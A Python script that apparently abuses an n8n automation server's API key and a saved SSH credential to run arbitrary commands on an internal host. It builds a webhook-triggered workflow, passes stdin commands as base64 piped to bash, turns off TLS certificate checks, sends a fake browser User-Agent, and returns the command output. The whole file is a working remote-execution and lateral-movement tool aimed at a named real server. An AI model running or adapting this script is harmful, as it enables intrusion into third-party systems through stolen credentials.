import json,os,sys,time,urllib.request,urllib.error,ssl,base64
KEY=open('/root/i83171/key.txt').read().strip()
BASE="https://n8n.smartosc.com/api/v1"; WEB="https://n8n.smartosc.com"; HOOK="i83171x"
CRED={'sshPassword':{'id':'5WDQOpl56orbLN69','name':'i79852-10-1-0-68-c'}}
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0 Safari/537.36'
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
HDRS={'X-N8N-API-KEY':KEY,'Content-Type':'application/json','Accept':'application/json','User-Agent':UA}
def req(method,path,body=None,timeout=40):
    d=json.dumps(body).encode() if body is not None else None
    r=urllib.request.Request(BASE+path,data=d,method=method,headers=HDRS)
    try:
        x=urllib.request.urlopen(r,timeout=timeout,context=ctx); return x.status,x.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e: return e.code,e.read().decode('utf-8','replace')[:200]
    except Exception as e: return 0,str(e)[:160]
def build(cmd):
    b=base64.b64encode(cmd.encode()).decode()
    full='echo '+b+' | base64 -d | bash'
    return {'name':'i83171-ssh','nodes':[
      {'parameters':{'path':HOOK,'httpMethod':'POST','responseMode':'lastNode','options':{}},'name':'Hook','type':'n8n-nodes-base.webhook','typeVersion':2,'webhookId':HOOK,'position':[0,0]},
      {'parameters':{'command':full},'name':'SSH','type':'n8n-nodes-base.ssh','typeVersion':1,'position':[240,0],'credentials':CRED}],
      'connections':{'Hook':{'main':[[{'node':'SSH','type':'main','index':0}]]}},'settings':{'executionOrder':'v1'}}
def ensure(cmd):
    wf='/root/i83171/wfid2.txt'
    wid=open(wf).read().strip() if os.path.exists(wf) else None
    if wid:
        sc,t=req('PUT','/workflows/'+wid,build(cmd))
        if sc!=200: wid=None
    if not wid:
        sc,t=req('POST','/workflows',build(cmd))
        if sc in (200,201):
            wid=json.loads(t)['id']; open(wf,'w').write(wid)
        else: print('POSTFAIL',sc,t[:160]); return None
    for i in range(3):
        sc,t=req('POST','/workflows/%s/activate'%wid,{})
        if sc in (200,201): return wid
        time.sleep(3)
    print('ACTFAIL',sc,t[:100]); return wid
def main():
    cmd=sys.stdin.read()
    if not ensure(cmd): return
    for i in range(4):
        try:
            r=urllib.request.Request(WEB+'/webhook/'+HOOK,data=b'',method='POST',headers={'User-Agent':UA})
            x=urllib.request.urlopen(r,timeout=200,context=ctx)
            print('---WH',x.status,'---'); print(x.read().decode('utf-8','replace')[:20000]); return
        except urllib.error.HTTPError as e: print('WH',e.code,e.read().decode('utf-8','replace')[:150]); time.sleep(4)
        except Exception as e: print('WHERR',str(e)[:120]); time.sleep(4)
main()
